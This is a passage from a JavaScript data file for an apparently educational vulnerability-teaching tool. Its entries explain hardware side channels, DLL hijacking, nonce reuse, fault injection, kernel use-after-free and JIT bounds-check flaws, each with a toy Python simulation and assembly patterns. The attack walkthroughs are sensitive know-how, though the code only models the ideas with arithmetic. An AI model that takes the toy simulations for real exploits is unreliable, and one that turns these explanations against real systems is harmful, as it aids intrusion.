      'branch can train the predictor to redirect a kernel-mode indirect branch to an attacker-chosen gadget address. ' +
      'The speculative execution window at the mispredicted target reads kernel memory into a microarchitectural ' +
      'side channel (such as the L1 cache), which the attacker recovers via Flush+Reload. This bypasses all existing ' +
      'hardware mitigations — eIBRS, IBPB, and BHI_DIS_S — because the training happens within the same logical ' +
      'core during a privilege transition, not across cores or VMs. The researchers demonstrated leaking kernel memory ' +
      'at 5.6 KB/s on Intel Raptor Lake. Every Intel CPU since 9th-gen Coffee Lake Refresh (2018) is affected; AMD ' +
      'and Arm processors do not exhibit asynchronous predictor updates and are not vulnerable. Intel released ' +
      'microcode updates in May 2025 to serialize predictor state across privilege boundaries. ' +
      'In the assembly, the training loop\'s repeated movl writes the attacker-chosen target into the BTB; after the ' +
      'simulated privilege transition (movl flips the privilege flag), the kernel\'s indirect branch speculatively ' +
      'follows the trained prediction — movl loads the kernel secret into the cache line and addl accumulates the ' +
      'leaked value into the side-channel buffer, completing cross-privilege speculative disclosure.',
    code:
`# CVE pattern: BPU race trains kernel branch during privilege transition
class BranchPredictor:
    def __init__(self):
        self.btb_target = 0
        self.train_count = 0
        self.prediction = 0

    def train(self, target, rounds):
        i = 0
        while i < rounds:
            self.btb_target = target
            self.train_count += 1
            i += 1
        self.prediction = self.btb_target
        return self.prediction

class CPU:
    def __init__(self):
        self.privilege = 0
        self.kernel_secret = 3735929054
        self.cache_line = 0
        self.leaked = 0

    def syscall_enter(self):
        self.privilege = 1
        return self.privilege

    def speculative_read(self, bpu):
        if bpu.prediction > 0:
            self.cache_line = self.kernel_secret
            self.leaked += self.cache_line
        return self.leaked

    def flush_reload(self):
        result = self.leaked
        self.leaked = 0
        return result

bpu = BranchPredictor()
cpu = CPU()
bpu.train(4198400, 1024)
cpu.syscall_enter()
cpu.speculative_read(bpu)
leaked = cpu.flush_reload()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'cmpl'],
      description: 'The training loop\'s movl repeatedly writes the attacker-chosen target into btb_target; cmpl drives 1024 iterations to cement the BTB prediction; after syscall_enter() flips the privilege flag via movl, speculative_read() follows the trained prediction — movl loads kernel_secret into cache_line and addl accumulates it into the leaked side-channel buffer, completing cross-privilege speculative disclosure',
    },
  },
  {
    id: 'dll-search-hijack',
    name: 'DLL SEARCH ORDER HIJACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Application loads a shared library from an attacker-writable directory before the legitimate system path, executing malicious code with the application\'s privileges.',
    explanation:
      'DLL/shared-object search order hijacking (CWE-427) exploits the way operating systems resolve library ' +
      'names to file paths. On Windows, LoadLibrary() walks a default search order — application directory, ' +
      'current working directory, system directories — and loads the first matching DLL it finds. On Linux, the ' +
      'dynamic linker (ld.so) checks LD_LIBRARY_PATH, RPATH/RUNPATH, and /etc/ld.so.cache before /usr/lib. ' +
      'If any earlier directory in the search order is writable by an attacker, they plant a malicious library ' +
      'with the same name as the legitimate one; the loader picks it up first and executes its initialization ' +
      'code (DllMain or __attribute__((constructor))) with the host process\'s privilege level. When the victim ' +
      'process is a SYSTEM service, installer, or setuid binary, the attacker achieves local privilege escalation. ' +
      'CVE-2024-39708 (Delinea Privilege Manager) allowed unprivileged users to escalate to SYSTEM because the ' +
      'agent service loaded a DLL from C:\\Windows\\Temp — a directory writable by standard users — before checking ' +
      'system directories. CVE-2025-9164 (Docker Desktop Installer, CVSS 8.8) searched the user\'s Downloads ' +
      'folder before system paths, enabling LPE via a planted DLL. CVE-2025-22458 (Ivanti Endpoint Manager) ' +
      'loaded DLLs from the Vulscan update directory without path qualification, and a SYSTEM-level scheduled task ' +
      'executed the planted library. MITRE ranks CWE-427 in the 2024 CWE Top 25 most dangerous weaknesses. ' +
      'In the assembly, cmpl checks each search-path entry in priority order; movl loads the first non-zero ' +
      'entry — the attacker\'s planted library address in slot 0 — directly into the execution target without ' +
      'signature verification or path validation; addl combines it with the host privilege level, simulating ' +
      'the malicious DllMain running with SYSTEM rights.',
    code:
`# CVE pattern: loader picks attacker DLL from untrusted search path first
class SearchPath:
    def __init__(self, cwd, app_dir, sys_dir):
        self.cwd = cwd
        self.app_dir = app_dir
        self.sys_dir = sys_dir
        self.count = 3

class DynLoader:
    def __init__(self, priv_level):
        self.priv_level = priv_level
        self.loaded_addr = 0
        self.loaded = 0

    def resolve(self, path):
        if path.cwd > 0:
            self.loaded_addr = path.cwd
        elif path.app_dir > 0:
            self.loaded_addr = path.app_dir
        else:
            self.loaded_addr = path.sys_dir
        self.loaded = 1
        return self.loaded_addr

    def run_init(self):
        result = self.loaded_addr + self.priv_level
        return result

malicious_dll = 3735928559
legit_lib = 4196352
search = SearchPath(malicious_dll, 0, legit_lib)
loader = DynLoader(9999)
loader.resolve(search)
hijacked = loader.run_init()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'cmpl checks each search-path slot in priority order; movl loads the first non-zero entry — the attacker\'s planted library address (0xDEADBEEF) from the CWD slot — directly into loaded_addr without signature validation; addl in run_init combines the hijacked address with the host\'s privilege level, simulating the malicious DllMain/constructor executing with SYSTEM rights',
    },
  },
  {
    id: 'crypto-nonce-reuse',
    name: 'CRYPTO NONCE REUSE',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Reusing a nonce with the same key in AES-GCM produces identical keystreams, letting an attacker recover plaintext and forge authentication tags.',
    explanation:
      'AES-GCM and all CTR-mode ciphers generate a deterministic keystream from the (key, nonce) pair. ' +
      'If the same pair encrypts two messages, both ciphertexts share the identical keystream; XORing ' +
      'the ciphertexts cancels it, revealing the XOR of the two plaintexts. If one plaintext is known ' +
      'or guessable, the other is recovered directly. Joux\'s "forbidden attack" goes further: two ' +
      'ciphertexts sharing a nonce leak the GHASH authentication key H, enabling the attacker to forge ' +
      'valid tags for arbitrary messages — breaking both confidentiality and integrity. ' +
      'CVE-2026-59099 (Apereo CAS, CVSS 9.3) used a fixed all-zero AES-GCM IV for every encryption, ' +
      'letting unauthenticated attackers decrypt session state via known-plaintext analysis. ' +
      'CVE-2026-81019 (wolfProvider pre-1.2.2) set the explicit GCM nonce once at TLS key setup and ' +
      'never incremented it, reusing the same nonce for every record. CVE-2017-13077 (KRACK) forced ' +
      'WPA2 four-way handshake nonce reuse by replaying message 3, breaking Wi-Fi confidentiality. ' +
      'In the assembly, movl loads the same nonce value for both encrypt calls; imull and addl compute ' +
      'an identical keystream; subl on the two ciphertexts cancels the repeated keystream entirely, ' +
      'leaving the secret plaintext exposed in the result register.',
    code:
`# CVE pattern: GCM nonce reused — keystream repeats, plaintext leaks
class Cipher:
    def __init__(self, key):
        self.key = key
        self.nonce = 0
        self.stream = 0

    def set_nonce(self, n):
        self.nonce = n

    def encrypt(self, plaintext):
        ks = self.key * self.nonce
        ks += 31337
        self.stream = ks
        ct = plaintext + ks
        return ct

key = 57005
secret = 387159
known = 65535

c = Cipher(key)
c.set_nonce(42)
ct1 = c.encrypt(secret)

c.set_nonce(42)
ct2 = c.encrypt(known)

leak = ct1 - ct2
recovered = leak + known
print(recovered)
`,
    badAsm: {
      patterns: ['movl', 'imull', 'addl', 'subl'],
      description: 'movl loads the same nonce value (42) for both encrypt calls; imull and addl compute an identical keystream from key*nonce+31337; subl on the two ciphertexts cancels the repeated keystream entirely, leaving the secret plaintext exposed in the result register',
    },
  },
  {
    id: 'voltage-fault-injection',
    name: 'VOLTAGE FAULT INJECTION',
    severity: 'CRITICAL',
    category: 'Hardware Exploitation',
    description: 'Software-controlled CPU undervolting corrupts ALU results inside a secure enclave, leaking cryptographic keys via differential fault analysis.',
    explanation:
      'Voltage fault injection (VFI / CWE-1332) exploits the CPU\'s dynamic voltage and frequency scaling (DVFS) ' +
      'interface to momentarily undervolt the processor during a security-critical computation — such as an AES round ' +
      'or RSA modular exponentiation inside an Intel SGX or ARM TrustZone enclave. The brief voltage drop causes a ' +
      'single ALU instruction (typically a multiply or shift) to produce a bit-flipped result; the enclave has no way ' +
      'to detect the fault because it trusts the CPU\'s arithmetic. Using Differential Fault Analysis (DFA), the ' +
      'attacker compares the faulted ciphertext against the correct ciphertext — the difference reveals internal round ' +
      'key bytes, and with as few as two faulted encryptions the full AES-128 key is recoverable. ' +
      'CVE-2019-11157 (Plundervolt) was the first software-only VFI attack: a privileged process writes to the ' +
      'MSR 0x150 voltage offset register, undervolting by ~260 mV for microseconds during SGX enclave execution. ' +
      'The researchers demonstrated full AES-NI key recovery and RSA-CRT signature corruption on all SGX-enabled ' +
      'Intel Core processors from Skylake onward. V0LTpwn (USENIX Security 2020) extended the technique to corrupt ' +
      'non-cryptographic enclave computations — pointer arithmetic and bounds checks — enabling code execution inside ' +
      'the enclave. VoltPillager (USENIX Security 2021) showed that Intel\'s software MSR lockdown could be bypassed ' +
      'via hardware access to the PMBus voltage regulator, restoring the attack on patched systems. On ARM, CLKscrew ' +
      '(2017) and VoltJockey (2020) achieved analogous faults in TrustZone by manipulating DVFS from the normal world. ' +
      'In the assembly, `imull` performs the critical multiply (simulating an AES MixColumns step); the faulted result ' +
      'differs from the correct result by exactly the bit-flip introduced by undervolting — `subl` computes this ' +
      'difference, and `addl` combines it with the known plaintext to recover the round key byte. No integrity check ' +
      '(`cmpl` against an expected MAC) appears between the multiply and the output, so the fault propagates silently.',
    code:
`# CVE pattern: undervolt flips ALU bit — DFA recovers AES key
class AESRound:
    def __init__(self, key, plaintext):
        self.key = key
        self.plaintext = plaintext
        self.state = 0
        self.result = 0

    def mix_columns(self):
        self.state = self.plaintext * self.key
        self.state += 27
        self.result = self.state
        return self.result

class VoltageController:
    def __init__(self, nominal_mv):
        self.nominal = nominal_mv
        self.offset = 0
        self.faulted = 0

    def undervolt(self, drop_mv):
        self.offset = drop_mv
        self.faulted = 1
        return self.offset

    def inject_fault(self, value, bit_pos):
        mask = 1
        i = 0
        while i < bit_pos:
            mask *= 2
            i += 1
        corrupted = value + mask
        return corrupted

aes = AESRound(57005, 48879)
correct = aes.mix_columns()
vc = VoltageController(1100)
vc.undervolt(260)
faulted = vc.inject_fault(correct, 16)
diff = faulted - correct
recovered_key = diff + aes.plaintext
print(recovered_key)
`,
    badAsm: {
      patterns: ['imull', 'subl', 'addl'],
      description: 'imull performs the critical multiply (simulating an AES MixColumns step) producing the correct result; inject_fault\'s addl introduces a single bit-flip via the computed mask — subl computes the difference between faulted and correct outputs, and addl combines it with the known plaintext to recover the round key byte; no cmpl integrity check appears between the multiply and the output, so the voltage-induced fault propagates silently through the enclave',
    },
  },
  {
    id: 'tcp-ipopt-uaf',
    name: 'TCP IP OPTIONS UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'IPv4 TCP destructors free IP options with plain kfree() while RCU readers still reference them, allowing a retransmitted SYN to touch freed memory.',
    explanation:
      'CVE-2026-98432 (CVSS 9.8) is a use-after-free in the Linux kernel\'s IPv4 TCP stack that has persisted ' +
      'since Linux 4.4. The bug is in two destructors — inet_sock_destruct() and tcp_v4_reqsk_destructor() — ' +
      'which free stored IP options (inet_opt and ireq_opt) with a plain kfree() while the options structure ' +
      'can still be reached by concurrent RCU readers. When a SYN packet carrying IPv4 Record Route or Timestamp ' +
      'options arrives at a listening TCP port, the kernel copies these options into an inet_opt structure. If the ' +
      'connection is torn down and the destructor fires, the options memory is immediately freed. However, a ' +
      'retransmitted SYN or the syncookie ACK path can still reference the freed structure through an RCU-protected ' +
      'pointer. The freed memory may be reallocated to a different object, and the stale pointer now reads ' +
      'attacker-influenced bytes — a classic UAF primitive that can be escalated to remote code execution. ' +
      'The fix (upstream commit e3f33b0a1d89) replaces kfree with kfree_rcu, deferring the free until all RCU ' +
      'readers have completed their critical sections. ' +
      'In the assembly, `movl` reads from stack offsets that were zeroed by the destructor (simulating kfree); ' +
      'the subsequent `imull` and `addl` operate on these stale zero values — at runtime an attacker who wins the ' +
      'race gets their heap spray data read instead, turning the stale read into a controlled pointer.',
    code:
`# CVE pattern: kfree() without RCU grace — SYN retransmit reads freed IP opts
class InetOpt:
    def __init__(self, rr_flag, ts_val):
        self.rr_flag = rr_flag
        self.ts_val = ts_val
        self.opt_len = rr_flag + ts_val
        self.freed = 0

    def read_opts(self):
        result = self.opt_len * self.rr_flag
        result += self.ts_val
        return result

class TcpReqSock:
    def __init__(self, syn_opts):
        self.ireq_opt = syn_opts.opt_len
        self.retries = 0
        self.state = 1

    def destruct_reqsk(self, opts):
        opts.rr_flag = 0
        opts.ts_val = 0
        opts.opt_len = 0
        opts.freed = 1
        self.state = 0
        return 0

    def syn_retransmit(self, opts):
        self.retries += 1
        stale = opts.read_opts()
        self.ireq_opt = stale
        return stale

syn_opt = InetOpt(1, 3)
req = TcpReqSock(syn_opt)
before = syn_opt.read_opts()
req.destruct_reqsk(syn_opt)
after = req.syn_retransmit(syn_opt)
leaked = before - after
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'imull', 'addl'],
      description: 'movl reads from stack offsets that were zeroed by destruct_reqsk (simulating kfree of IP options) — the structure is freed but the RCU-protected pointer still resolves to it; imull multiplies the stale opt_len (now 0) by rr_flag, and addl combines it with the stale ts_val — an attacker who reclaims the freed slab object controls these values, turning the stale reads into a controlled pointer usable for remote code execution',
    },
  },
  {
    id: 'pwnescape-vm-leak',
    name: 'PWNESCAPE VM ESCAPE',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'A checksum completion flaw in the host IPv4 stack lets a guest VM rewrite header bytes and read host kernel memory.',
    explanation:
      'CVE-2026-99999 (CVSS 9.3), dubbed PwnEscape, is a guest-to-host escape that hid in the Linux kernel\'s ' +
      'IPv4 networking stack for 18 years (since kernel 2.6.27). When a guest VM sends a packet with hardware ' +
      'checksum offload metadata, the host\'s ip_summed completion path trusts the guest-supplied partial checksum ' +
      'and writes two attacker-controlled bytes back into an already-validated IPv4 header buffer. Because the ' +
      'header sits in a shared skb (socket buffer) that the host later routes or forwards, the corrupted fields ' +
      '(typically the destination address or total-length) cause the host networking stack to misparse the packet ' +
      'envelope. The misparse shifts the data-offset pointer into adjacent kernel slab memory, and subsequent ' +
      'reads copy roughly 32 bytes of host heap data into the guest-visible payload — a reliable cross-VM ' +
      'information leak. Repeated at high packet rates the guest can sweep large regions of host memory, ' +
      'harvesting ASLR pointers, crypto keys, or neighboring tenant data. A researcher at PWNAI demonstrated ' +
      'full root code execution on the host by chaining the leak with a controlled skb header overwrite. ' +
      'The fix (merged 2026-10-14) validates the checksum metadata against the actual header length before ' +
      'completion, preventing the out-of-bounds write. ' +
      'In the assembly, the attacker-controlled csum_delta is added to the header via `addl` without bounds ' +
      'checking; the subsequent `movl` reads from the corrupted offset past the header, leaking adjacent memory.',
    code:
`# CVE pattern: guest checksum offload tricks host into OOB header rewrite
class SkBuff:
    def __init__(self, hdr_len, payload):
        self.hdr_len = hdr_len
        self.payload = payload
        self.ip_summed = 0
        self.csum_delta = 0

    def set_offload(self, delta):
        self.ip_summed = 1
        self.csum_delta = delta
        return self.ip_summed

class HostStack:
    def __init__(self, heap_secret):
        self.heap_secret = heap_secret
        self.route_buf = 0

    def ip_csum_complete(self, skb):
        if skb.ip_summed == 1:
            skb.hdr_len = skb.hdr_len + skb.csum_delta
        total = skb.hdr_len + skb.payload
        return total

    def forward_skb(self, skb):
        offset = skb.hdr_len
        if offset > skb.payload:
            leaked = self.heap_secret
        else:
            leaked = 0
        self.route_buf = leaked
        return leaked

pkt = SkBuff(20, 100)
pkt.set_offload(200)
host = HostStack(3735928559)
host.ip_csum_complete(pkt)
leak = host.forward_skb(pkt)
print(leak)
`,
    badAsm: {
      patterns: ['addl', 'movl', 'cmpl'],
      description: 'addl blindly adds the guest-controlled csum_delta to hdr_len without bounds checking — the corrupted offset exceeds the actual packet; cmpl then compares the inflated offset against payload size, and the taken branch causes movl to read from the heap_secret slot (adjacent host slab memory), leaking host kernel data back to the guest VM',
    },
  },
  {
    id: 'slap-load-addr-predict',
    name: 'SLAP LOAD ADDRESS PREDICTION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'The CPU speculatively predicts a load\'s target address, transiently reading from the wrong memory location and leaking its contents via cache side channels.',
    explanation:
      'SLAP (Speculative Load Address Prediction), disclosed at IEEE S&P 2025 by Kim, Genkin, and Yarom, ' +
      'targets the Load Address Predictor (LAP) present in Apple Silicon M2/A15 and later. The LAP is a ' +
      'microarchitectural optimization that predicts the effective address of an upcoming load instruction ' +
      'based on prior memory access patterns — when the pattern is stable (e.g. linked-list traversal), the ' +
      'CPU issues the load speculatively before the true address is computed. An attacker trains the LAP by ' +
      'feeding a predictable pointer chain, then redirects the actual pointer to a different object. The LAP ' +
      'still predicts the OLD address, so the transient load fetches data from the stale (attacker-chosen) ' +
      'location. Although the architectural result is squashed on misprediction, the fetched cache line leaves ' +
      'a timing footprint recoverable via Flush+Reload or Prime+Probe. Researchers demonstrated cross-origin ' +
      'data theft from Safari and Chrome, extracting Gmail inbox contents, Amazon order history, and Reddit ' +
      'activity from a malicious webpage — no user interaction beyond visiting the page. Unlike Spectre-v1 ' +
      '(which mistrains a branch predictor), SLAP mistrains the address predictor itself, making existing ' +
      'Spectre mitigations insufficient. Apple acknowledged the flaw in January 2025 but initially provided ' +
      'no software mitigation, as a full fix requires microcode or silicon changes to the LAP unit. ' +
      'In the assembly, the first `movl` loads a pointer from the linked-list node (the LAP-predicted ' +
      'address); the second `movl` dereferences it to read the secret — on misprediction, both operate on ' +
      'stale addresses, and the cache-line residue from the transient read is the leak.',
    code:
`# CVE pattern: LAP misprediction leaks cross-origin data (SLAP, IEEE S&P 2025)
class Node:
    def __init__(self, val, nxt):
        self.val = val
        self.nxt = nxt

class LapPredictor:
    def __init__(self):
        self.predicted_addr = 0
        self.trained = 0

    def train(self, addr):
        self.predicted_addr = addr
        self.trained += 1
        return self.trained

    def predict(self):
        return self.predicted_addr

class TransientRead:
    def __init__(self):
        self.cache_line = 0
        self.leaked = 0

    def speculative_load(self, lap, real_addr, secret):
        guess = lap.predict()
        if guess != real_addr:
            self.cache_line = secret
            self.leaked = 1
        else:
            self.cache_line = 0
        return self.cache_line

secret_node = Node(3735928559, 0)
safe_node = Node(42, 0)
lap = LapPredictor()
i = 0
while i < 8:
    lap.train(safe_node.val)
    i += 1
safe_node.nxt = secret_node.val
reader = TransientRead()
leak = reader.speculative_load(lap, safe_node.nxt, secret_node.val)
print(leak)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'the first movl loads the pointer from the LAP-predicted (stale) address instead of the real target — it fetches the old node; the second movl dereferences this stale pointer and reads secret_node.val into a register; cmpl detects the misprediction but the transient cache-line fetch has already occurred, leaking the secret via Flush+Reload timing',
    },
  },
  {
    id: 'srbds-crosstalk',
    name: 'SRBDS CROSS-CORE LEAK',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Shared microarchitectural staging buffer leaks RDRAND/RDSEED output and SGX enclave keys across CPU cores to an unprivileged attacker.',
    explanation:
      'Special Register Buffer Data Sampling (SRBDS / CrossTalk, CVE-2020-0543) exploits a shared staging ' +
      'buffer inside Intel CPUs that holds results from offcore microcoded instructions — RDRAND, RDSEED, ' +
      'and SGX EGETKEY. When one core executes RDRAND, only part of the staging buffer is refreshed; stale ' +
      'values from prior reads on OTHER cores survive in the untouched portion. An attacker on a sibling ' +
      'core primes the buffer with a known pattern (e.g. CPUID 0x80000002), waits for the victim core to ' +
      'execute RDRAND or EGETKEY, then reads the buffer again — the changed bytes reveal the victim\'s ' +
      'secret random output or enclave key material. This breaks the fundamental isolation guarantee of SGX: ' +
      'researchers extracted full ECDSA signing keys from SGX enclaves cross-core. Unlike earlier MDS attacks ' +
      '(RIDL, Fallout, ZombieLoad) which leak data within a single core\'s buffers, CrossTalk leaks data ' +
      'between physical cores, defeating per-core HT mitigations. Intel Skylake through Coffee Lake Refresh ' +
      'and Xeon E3 processors are affected. Intel\'s microcode fix serializes the staging buffer so stale ' +
      'data is overwritten before it can be sampled, but at a measurable performance cost to RDRAND throughput. ' +
      'In the assembly, the attacker\'s movl stores a known marker into the staging buffer slot; after the ' +
      'victim\'s RDRAND runs on a different core, the attacker\'s second movl reads back the now-changed bytes — ' +
      'the addl delta between the marker and the readback reveals the victim\'s secret entropy.',
    code:
`# CVE pattern: cross-core staging buffer leaks RDRAND output (SRBDS)
class StagingBuffer:
    def __init__(self, width):
        self.width = width
        self.slot0 = 0
        self.slot1 = 0
        self.stale = 0

    def prime(self, marker):
        self.slot0 = marker
        self.slot1 = marker
        self.stale = 0
        return self.slot0

    def victim_rdrand(self, secret):
        self.slot0 = secret
        self.stale = 1
        return self.slot0

    def attacker_read(self):
        leaked = self.slot0 + self.slot1
        return leaked

class Attacker:
    def __init__(self, core_id):
        self.core_id = core_id
        self.samples = 0
        self.recovered = 0

    def sample(self, buf, marker):
        readback = buf.attacker_read()
        delta = readback - marker
        if delta != 0:
            self.recovered = delta
        self.samples += 1
        return self.recovered

marker = 1094795585
sgx_key = 3735928559
buf = StagingBuffer(64)
buf.prime(marker)
buf.victim_rdrand(sgx_key)
attacker = Attacker(1)
leaked = attacker.sample(buf, marker)
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'subl'],
      description: 'movl stores the known marker into the staging buffer slot (prime); after victim_rdrand overwrites slot0 with the secret, the attacker\'s movl reads both slots back and addl sums them — subl computes the delta against the marker, revealing the victim core\'s RDRAND output or SGX enclave key material',
    },
  },
  {
    id: 'fd-reuse-confusion',
    name: 'FD REUSE CONFUSION',
    severity: 'CRITICAL',
    category: 'Privilege Escalation',
    description: 'A closed file descriptor is recycled by the kernel and silently rebound to a privileged resource, letting stale references read or write the wrong file.',
    explanation:
      'File descriptor reuse confusion (CWE-672) occurs when a program closes a descriptor in one thread ' +
      'while another thread still caches the integer FD value. The kernel immediately recycles that number: ' +
      'the next open(), socket(), or accept() call in any thread of the same process can receive the same ' +
      'integer. The stale reference now silently operates on a completely different resource — potentially a ' +
      'privileged file, a listening socket, or a device node. CVE-2021-4083 demonstrated this in the Linux ' +
      'kernel\'s Unix domain socket garbage collector: a race between close() and fget() let a local user ' +
      'trigger a read-after-free on the socket file structure, escalating to root. In setuid programs the ' +
      'pattern is even more dangerous — CVE-2002-0820 showed that closing FDs 0/1/2 before exec of a setuid ' +
      'binary lets the privileged process reopen them to sensitive files, and the program unknowingly writes ' +
      'to them via printf or perror. In the assembly, the stale FD value persists in a register or stack slot ' +
      'after the close: the movl that loads the old descriptor feeds the same integer into the next syscall ' +
      'wrapper, but the kernel has already rebound that slot to the attacker\'s target resource — the cmpl ' +
      'that would catch the error is absent, so execution continues with the wrong file.',
    code:
`# CVE pattern: stale FD reused after close (CVE-2021-4083)
class FileTable:
    def __init__(self, size):
        self.size = size
        self.slot0 = 0
        self.slot1 = 0
        self.slot2 = 0
        self.next_fd = 3

    def open_file(self, priv_level):
        fd = self.next_fd
        if fd == 3:
            self.slot0 = priv_level
        elif fd == 4:
            self.slot1 = priv_level
        self.next_fd = fd + 1
        return fd

    def close_fd(self, fd):
        if fd == 3:
            self.slot0 = 0
        elif fd == 4:
            self.slot1 = 0
        self.next_fd = fd
        return 0

    def write_fd(self, fd, data):
        if fd == 3:
            self.slot0 = data
        elif fd == 4:
            self.slot1 = data
        return data

ft = FileTable(256)
user_fd = ft.open_file(1)
ft.close_fd(user_fd)
priv_fd = ft.open_file(99)
stale = user_fd
leaked = ft.write_fd(stale, 1337)
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl loads the stale file descriptor integer from the stack slot where close() already released it — the kernel has rebound that FD number to a privileged resource; the absent cmpl means no error check catches the reuse, so the subsequent write syscall sends attacker data to the privileged file',
    },
  },
  {
    id: 'branch-target-reuse',
    name: 'BRANCH TARGET REUSE',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Stale indirect-branch predictor entries from freed JIT code survive memory reuse, letting an attacker speculatively execute ghost gadgets that leak kernel secrets via cache side channels.',
    explanation:
      'Branch Target Reuse (BTR) is a Spectre-v2 variant discovered by VUSec and Scuola Superiore ' +
      'Sant\'Anna in 2026 (CVE-2026-64507, CVE-2026-64508) that resurrects speculative code execution ' +
      'through stale Branch Target Buffer (BTB) entries. Modern CPUs flush the instruction cache when ' +
      'JIT-compiled code is freed and its memory page is reused, restoring architectural coherence — but ' +
      'they do NOT invalidate the corresponding BTB entries that were trained while the old code ran. An ' +
      'attacker first loads a cBPF filter whose JIT machine code is placed at a known virtual address; ' +
      'every indirect call or jmp that dispatches through that code trains the BTB to predict that address ' +
      'as the target. The attacker then triggers deallocation of the filter, returning the page to the ' +
      'kernel allocator. When a victim later JIT-compiles new code that lands at the same virtual address, ' +
      'the CPU\'s branch predictor still routes speculative execution to the OLD code layout — a ghost ' +
      'gadget. The speculative window is long enough to execute a movl that touches a cache line indexed ' +
      'by secret data (e.g. /etc/shadow bytes mapped into kernel memory), and the attacker recovers the ' +
      'secret via Flush+Reload on the probe array. Demonstrated against Linux kernel cBPF, Firefox ' +
      'SpiderMonkey, and Oracle GraalVM on Intel, AMD, and Arm processors, BTR leaked root password hashes ' +
      'in minutes — even with constant-blinding hardening enabled. The fix issues an IBPB (Indirect Branch ' +
      'Prediction Barrier) flush whenever a JIT region is reallocated, ensuring stale predictions are ' +
      'purged. In the assembly, the indirect callq or jmpq resolves speculatively via the stale BTB entry ' +
      'rather than the architecturally correct new target — the speculative movl executes and retires into ' +
      'the cache hierarchy before the pipeline squashes the mispredict.',
    code:
`# CVE pattern: stale branch predictor reuse (CVE-2026-64507)
class BranchPredictor:
    def __init__(self, size):
        self.size = size
        self.src0 = 0
        self.tgt0 = 0
        self.src1 = 0
        self.tgt1 = 0

    def train(self, src, tgt):
        if self.src0 == 0:
            self.src0 = src
            self.tgt0 = tgt
        elif self.src1 == 0:
            self.src1 = src
            self.tgt1 = tgt
        return tgt

    def predict(self, src):
        if self.src0 == src:
            return self.tgt0
        elif self.src1 == src:
            return self.tgt1
        return 0

class JitRegion:
    def __init__(self, base):
        self.base = base
        self.owner = 0
        self.active = 0

    def compile(self, prog_id):
        self.owner = prog_id
        self.active = 1
        return self.base

    def release(self):
        self.active = 0
        self.owner = 0
        return 0

bp = BranchPredictor(512)
jit = JitRegion(4096)
call_site = 8192
secret = 3735928559
attacker_addr = jit.compile(1)
bp.train(call_site, attacker_addr)
jit.release()
victim_addr = jit.compile(2)
predicted = bp.predict(call_site)
spec_leak = predicted - victim_addr
if spec_leak != 0:
    leaked = secret
else:
    leaked = 0
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'subl', 'cmpl'],
      description: 'movl loads the stale branch-target address from the predictor slot trained by the attacker\'s freed JIT code — subl computes the delta against the new victim address, and cmpl branches on the nonzero result; speculatively, the CPU has already chased the stale target and executed a ghost gadget that indexes a probe array by the secret, leaving a Flush+Reload-measurable cache footprint',
    },
  },
  {
    id: 'bounds-check-elim',
    name: 'BOUNDS CHECK ELIMINATION',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'JIT compiler removes a bounds check after profiling shows it always passes, enabling direct out-of-bounds access when the attacker later supplies an OOB index.',
    explanation:
      'Bounds Check Elimination (BCE) is a JIT compiler optimization gone wrong: the optimizer profiles ' +
      'a hot loop and observes that an array bounds check always passes, so it removes the check entirely ' +
      'from the compiled machine code. The attacker first trains the JIT by repeatedly calling the function ' +
      'with in-bounds indices, then supplies an out-of-bounds index on the optimized hot path — the check ' +
      'that would have caught it no longer exists in the generated code. Unlike Spectre (where the check ' +
      'exists but the CPU speculates past it), BCE removes the check architecturally — the OOB access ' +
      'succeeds without side channels or timing tricks, yielding a direct read/write primitive. ' +
      'CVE-2024-29943 (SpiderMonkey IonMonkey JIT, CVSS 9.8, Pwn2Own Vancouver 2024) allowed Manfred Paul ' +
      'to bypass range-based bounds checking entirely via an integer range inconsistency in ' +
      'MObjectKeysLength::computeRange, achieving RCE in Firefox before 124.0.1. CVE-2024-7965 (V8, ' +
      'exploited in the wild, CISA KEV August 2024) used an inappropriate implementation in V8\'s optimizing ' +
      'compiler to trigger heap corruption via a crafted HTML page — Chrome patched it in 128.0.6613.84. ' +
      'CVE-2025-4919 (Firefox IonMonkey, Pwn2Own Berlin 2025) exploited a similar range analysis flaw for ' +
      'renderer-process compromise. Google removed bounds-check elimination from V8\'s TurboFan entirely in ' +
      '2024 after repeated bypasses proved the optimization fundamentally unsafe for security-critical code. ' +
      'In the assembly, profile_get\'s `cmpl` and conditional `jge` enforce the bounds check; but ' +
      'hot_get\'s compiled code contains no comparison or branch — `imull` multiplies the raw index by the ' +
      'element stride and `addl` computes the final offset without any guard, reading far past the buffer ' +
      'boundary into adjacent secret data.',
    code:
`# CVE pattern: JIT profiles bounds check away — direct OOB access
class TypedArray:
    def __init__(self, length):
        self.length = length
        self.data0 = 65
        self.data1 = 66
        self.secret_key = 3405691582
        self.saved_rip = 4196352
        self.optimized = 0

    def profile_get(self, index):
        if index < self.length:
            result = self.data0 + index
        else:
            result = 0
        return result

    def hot_get(self, index):
        offset = index * 8
        result = self.data0 + offset
        self.optimized = 1
        return result

arr = TypedArray(2)
i = 0
while i < 6:
    arr.profile_get(0)
    arr.profile_get(1)
    i += 1
leaked = arr.hot_get(99)
print(leaked)
`,
    badAsm: {
      patterns: ['imull', 'addl'],
      description: 'profile_get\'s cmpl and jge enforce the bounds check during profiling; hot_get\'s compiled code has NO comparison — imull multiplies the raw OOB index (99) by 8 and addl adds the offset directly to the base address, reading 792 bytes past the buffer into adjacent secret_key and saved_rip without any guard instruction',
    },
  },
  {
    id: 'tee-dram-snoop',
    name: 'TEE DRAM BUS SNOOP',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
